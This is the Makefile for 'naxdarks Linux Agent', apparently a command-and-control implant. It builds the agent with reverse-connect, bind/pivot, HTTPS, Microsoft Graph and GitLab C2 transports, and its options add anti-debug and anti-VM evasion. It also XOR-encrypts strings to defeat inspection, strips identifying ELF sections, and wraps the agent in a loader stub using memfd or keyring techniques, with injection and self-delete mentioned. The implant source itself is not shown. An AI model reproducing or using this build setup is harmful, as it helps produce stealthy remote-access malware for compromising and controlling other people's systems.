# naxdarks Linux Agent — Makefile
#
# CONNECT-OUT mode:
#   make NAX_TCP_MODE=connect \
#        NAX_C2_HOST=10.0.0.1 NAX_C2_PORT=4444 \
#        NAX_AES_KEY=<32hexchars> NAX_LISTENER_WM=0xdeadbeef
#
# BIND / PIVOT mode:
#   make NAX_TCP_MODE=bind \
#        NAX_BIND_PORT=4444 NAX_BIND_HOST=0.0.0.0 \
#        NAX_AES_KEY=<32hexchars> NAX_LISTENER_WM=0xdeadbeef
#
# Add NAX_DEBUG=1 to either for verbose debug output (prints to stderr).
# Add NAX_OPSEC=1 to enable anti-debug/anti-VM.
# The agent is always wrapped with the stub except when NAX_FORMAT=so.

CC           ?= gcc
STRIP        ?= $(patsubst %-gcc,%-strip,$(filter %-gcc,$(CC)))
ifeq ($(STRIP),)
  STRIP      := strip
endif
NAX_AES_KEY     ?= 00000000000000000000000000000000
NAX_LISTENER_WM ?= 0xDEADBEEF
NAX_TCP_MODE    ?= connect
NAX_C2_HOST     ?= 127.0.0.1
NAX_C2_PORT     ?= 4444
NAX_BIND_PORT   ?= 4444
NAX_BIND_HOST   ?= 0.0.0.0
NAX_DEBUG       ?= 0
NAX_FORMAT      ?= elf
NAX_OPSEC       ?= 0
NAX_SLEEP_MS    ?= 5000
NAX_JITTER_PCT  ?= 0
NAX_STUB        ?= 1
# Loader technique: 0=auto 1=tmpfile 2=keyring 3=memfd
NAX_LOADER_METHOD ?= 0

comma           := ,
STUB_DIR        := src/stub
STUB_SRC        := $(STUB_DIR)/stub.c
STUB_PAYLOAD    := $(STUB_DIR)/stub_payload.h

# C tools (replace Python scripts — no Python dependency)
RODATA_CRYPT    := $(STUB_DIR)/rodata_crypt
STUB_GEN        := $(STUB_DIR)/gen_stub_payload
RODATA_CRYPT_SRC := $(STUB_DIR)/rodata_crypt.c
STUB_GEN_SRC    := $(STUB_DIR)/gen_stub_payload.c

BOF_SDK_DIR := deps/elf-bof
BOF_SDK_INC := $(BOF_SDK_DIR)/include

RVVM_DIR    := deps/rvvm
RVVM_SRC    := $(RVVM_DIR)/rvvm_nax.c
RVVM_ASYNC  := $(RVVM_DIR)/rvvm_async.c

CFLAGS := -D_GNU_SOURCE -Os -Wall -Wextra -I $(BOF_SDK_INC) -I $(RVVM_DIR) \
          -Wno-unused-parameter \
          -Wno-stringop-truncation \
          -Wno-format-truncation \
          -Wno-pointer-to-int-cast \
          -fPIE \
          -fno-builtin \
          -fvisibility=hidden \
          -fstack-protector-strong \
          -Iinclude \
          -DNAX_AES_KEY=\"$(NAX_AES_KEY)\" \
          -DNAX_LISTENER_WM=$(NAX_LISTENER_WM) \
          -DNAX_SLEEP_MS=$(NAX_SLEEP_MS) \
          -DNAX_JITTER_PCT=$(NAX_JITTER_PCT)

LDFLAGS := -pie -Wl,-Bstatic -lpthread -lz -Wl,-Bdynamic -Wl,-z,relro,-z,now -Wl,-z,noexecstack
OUTDIR  := _bin

ifeq ($(CC),aarch64-linux-gnu-gcc)
  BOF_SDK_LIB := $(BOF_SDK_DIR)/lib/libelf_bof_arm64.a
else
  BOF_SDK_LIB := $(BOF_SDK_DIR)/lib/libelf_bof_x64.a
endif

# ===== mode =====
ifeq ($(NAX_TCP_MODE),bind)
  CFLAGS  += -DNAX_TCP_MODE_BIND \
             -DNAX_BIND_PORT=$(NAX_BIND_PORT) \
             -DNAX_BIND_HOST=\"$(NAX_BIND_HOST)\"
  SUFFIX  := _bind
  SRCS    := src/agent.c src/Core/crypto.c src/Core/packer.c \
             src/Core/sysinfo.c src/Commands/commands.c \
             src/Commands/tunnel.c \
             src/Commands/zip.c \
             $(RVVM_SRC) $(RVVM_ASYNC) \
             src/Transport/tcp_bind.c
  ifeq ($(SSL_LIBS),)
    SSL_LIBS  := $(shell pkg-config --libs   openssl 2>/dev/null || echo -lssl -lcrypto)
  endif
  ifeq ($(SSL_CFLAGS),)
    SSL_CFLAGS := $(shell pkg-config --cflags openssl 2>/dev/null)
  endif
  CFLAGS      += $(SSL_CFLAGS)
  LDFLAGS_EXTRA := $(SSL_LIBS)
else ifeq ($(NAX_TCP_MODE),https)
  CFLAGS  += -DNAX_HTTPS_MODE \
             -DNAX_C2_HOST=\"$(NAX_C2_HOST)\" \
             -DNAX_C2_PORT=$(NAX_C2_PORT)
  SUFFIX  := _https
  SRCS    := src/agent.c src/Core/crypto.c src/Core/packer.c \
             src/Core/sysinfo.c src/Commands/commands.c \
             src/Commands/tunnel.c \
             src/Commands/zip.c \
             $(RVVM_SRC) $(RVVM_ASYNC) \
             src/Transport/https.c \
             src/Transport/https_profile.c
  # libcurl (replaces hand-rolled OpenSSL TLS/HTTP).
  # Uses pkg-config when available; falls back to -lcurl.
  # For cross-compile set CURL_CFLAGS / CURL_LIBS manually, e.g.:
  #   make NAX_TCP_MODE=https CC=aarch64-linux-gnu-gcc \
  #        CURL_CFLAGS="-I/usr/include/aarch64-linux-gnu" \
  #        CURL_LIBS="-L/usr/lib/aarch64-linux-gnu -lcurl"
  ifeq ($(CURL_LIBS),)
    CURL_LIBS  := $(shell pkg-config --libs   libcurl 2>/dev/null || echo -lcurl)
  endif
  ifeq ($(CURL_CFLAGS),)
    CURL_CFLAGS := $(shell pkg-config --cflags libcurl 2>/dev/null)
  endif
  CFLAGS  += $(CURL_CFLAGS)
  LDFLAGS  = -pie -Wl,-Bstatic -lpthread -lz -Wl,-Bdynamic \
             $(CURL_LIBS) -lssl -lcrypto -Wl,-z,relro,-z,now -Wl,-z,noexecstack
  LDFLAGS_EXTRA :=
else ifeq ($(NAX_TCP_MODE),graph)
  # Graph params come from nax_config.h (SAS token has chars unsafe for -D)
  CFLAGS  += -DNAX_GRAPH_MODE
  SUFFIX  := _graph
  SRCS    := src/agent.c src/Core/crypto.c src/Core/packer.c \
             src/Core/sysinfo.c src/Commands/commands.c \
             src/Commands/tunnel.c \
             src/Commands/zip.c \
             $(RVVM_SRC) $(RVVM_ASYNC) \
             src/Transport/graph.c
  ifeq ($(CURL_LIBS),)
    CURL_LIBS  := $(shell pkg-config --libs   libcurl 2>/dev/null || echo -lcurl)
  endif
  ifeq ($(CURL_CFLAGS),)
    CURL_CFLAGS := $(shell pkg-config --cflags libcurl 2>/dev/null)
  endif
  CFLAGS        += $(CURL_CFLAGS)
  LDFLAGS_EXTRA := $(CURL_LIBS) -lssl -lcrypto
else ifeq ($(NAX_TCP_MODE),gitlab)
  # GitLab params come from nax_config.h (token has chars unsafe for -D)
  CFLAGS  += -DNAX_GITLAB_MODE
  SUFFIX  := _gitlab
  SRCS    := src/agent.c src/Core/crypto.c src/Core/packer.c \
             src/Core/sysinfo.c src/Commands/commands.c \
             src/Commands/tunnel.c \
             src/Commands/zip.c \
             $(RVVM_SRC) $(RVVM_ASYNC) \
             src/Transport/gitlab.c
  ifeq ($(CURL_LIBS),)
    CURL_LIBS  := $(shell pkg-config --libs   libcurl 2>/dev/null || echo -lcurl)
  endif
  ifeq ($(CURL_CFLAGS),)
    CURL_CFLAGS := $(shell pkg-config --cflags libcurl 2>/dev/null)
  endif
  CFLAGS        += $(CURL_CFLAGS)
  LDFLAGS_EXTRA := $(CURL_LIBS) -lssl -lcrypto
else
  CFLAGS  += -DNAX_C2_HOST=\"$(NAX_C2_HOST)\" \
             -DNAX_C2_PORT=$(NAX_C2_PORT)
  SUFFIX  :=
  SRCS    := src/agent.c src/Core/crypto.c src/Core/packer.c \
             src/Core/sysinfo.c src/Commands/commands.c \
             src/Commands/tunnel.c \
             src/Commands/zip.c \
             $(RVVM_SRC) $(RVVM_ASYNC) \
             src/Transport/tcp.c
  # TLS via OpenSSL — for cross-compile ARM64:
  #   SSL_CFLAGS="-I/usr/include/aarch64-linux-gnu"
  #   SSL_LIBS="-L/usr/lib/aarch64-linux-gnu -lssl -lcrypto"
  ifeq ($(SSL_LIBS),)
    SSL_LIBS  := $(shell pkg-config --libs   openssl 2>/dev/null || echo -lssl -lcrypto)
  endif
  ifeq ($(SSL_CFLAGS),)
    SSL_CFLAGS := $(shell pkg-config --cflags openssl 2>/dev/null)
  endif
  CFLAGS        += $(SSL_CFLAGS)
  LDFLAGS_EXTRA := $(SSL_LIBS)
endif

# ===== opsec =====
ifeq ($(NAX_OPSEC),1)
  CFLAGS  += -DNAX_OPSEC=1
  SRCS    += src/Opsec/opsec.c
endif

# ===== stub =====
ifeq ($(NAX_FORMAT),so)
  NAX_STUB := 0
endif
ifeq ($(NAX_FORMAT),exe)
  NAX_STUB := 0
endif

# ===== debug =====
ifeq ($(NAX_DEBUG),1)
  CFLAGS  += -DNAX_DEBUG -g -O0
  SUFFIX  := $(SUFFIX)_debug
  NAX_STUB := 0
endif

# ===== format =====
ifeq ($(NAX_FORMAT),so)
  SRCS   += src/shared.c
  CFLAGS := $(subst -fPIE,-fPIC,$(CFLAGS))
  CFLAGS += -fno-ident
  LDFLAGS := $(subst -pie,-shared,$(LDFLAGS))
  LDFLAGS := $(subst -Wl$(comma)-Bstatic -lpthread -lz -Wl$(comma)-Bdynamic,-lpthread -lz,$(LDFLAGS))
  LDFLAGS += -Wl,--version-script=src/stub/export.map
  LDFLAGS += -Wl,--exclude-libs,ALL
  LDFLAGS += -Wl,--build-id=none
  SUFFIX := $(SUFFIX).so
  RODATA_ENCRYPT := 1
else ifeq ($(NAX_FORMAT),exe)
  # Standalone executable: runs as a normal process (no injection, no
  # self-delete), but with .rodata XOR-encrypted at build time so
  # strings(1) reveals nothing.  A constructor in exe.c decrypts it
  # before agent_run() starts.
  SRCS   += src/exe.c
  CFLAGS += -DNAX_FORMAT_EXE
  RODATA_ENCRYPT := 1
  SUFFIX := $(SUFFIX)_exe
else
  SRCS   += src/main.c
  RODATA_ENCRYPT := 0
endif

TARGET  := $(OUTDIR)/nax_linux$(SUFFIX)

.PHONY: all clean _build tools

all:
	@$(MAKE) --no-print-directory clean
	@$(MAKE) --no-print-directory _build

# Build the C post-build tools (once, natively — always with the host gcc)
tools: $(RODATA_CRYPT) $(STUB_GEN)

$(RODATA_CRYPT): $(RODATA_CRYPT_SRC)
	gcc -O2 -o $@ $<

$(STUB_GEN): $(STUB_GEN_SRC)
	gcc -O2 -o $@ $<

ifeq ($(NAX_STUB),1)
_build: tools $(OUTDIR) $(OUTDIR)/.stub_built
else
_build: tools $(OUTDIR) $(TARGET)
	@echo "[+] Built: $(TARGET)"
endif

# --- 1. Agente ---
$(TARGET): $(SRCS)
	$(CC) $(CFLAGS) $(SRCS) -o $(TARGET) $(BOF_SDK_LIB) $(LDFLAGS) $(LDFLAGS_EXTRA)
ifeq ($(RODATA_ENCRYPT),1)
	@echo "[+] Encrypting .rodata in $(TARGET)"
	$(RODATA_CRYPT) $(TARGET)
endif
ifeq ($(NAX_FORMAT),so)
	@objcopy --remove-section=.comment \
	         --remove-section=.note.GNU-stack \
	         --remove-section=.note.gnu.build-id \
	         --remove-section=.note.ABI-tag \
	         $(TARGET) 2>/dev/null || true
endif
ifeq ($(NAX_DEBUG),0)
	$(STRIP) --strip-all $(TARGET)
endif

$(OUTDIR):
	mkdir -p $(OUTDIR)

# --- 2. Stub (solo si NAX_STUB=1) ---
ifeq ($(NAX_STUB),1)

$(STUB_PAYLOAD): $(TARGET) $(STUB_GEN)
	@echo "[+] Generating stub payload from $(TARGET)"
	$(STUB_GEN) $(TARGET) $(STUB_DIR)

$(OUTDIR)/.stub_built: $(TARGET) $(STUB_PAYLOAD) $(STUB_SRC)
	@echo "[+] Wrapping $(TARGET) with stub (loader=NAX_LOADER_METHOD=$(NAX_LOADER_METHOD))"
	$(CC) $(CFLAGS) -DNAX_LOADER_METHOD=$(NAX_LOADER_METHOD) $(STUB_SRC) -o $(TARGET)
ifeq ($(NAX_DEBUG),0)
	$(STRIP) $(TARGET)
endif
	@touch $@
	@echo "[+] Built: $(TARGET)"

endif

clean:
	rm -rf $(OUTDIR)
	rm -f $(STUB_PAYLOAD)

clean-tools:
	rm -f $(RODATA_CRYPT) $(STUB_GEN)
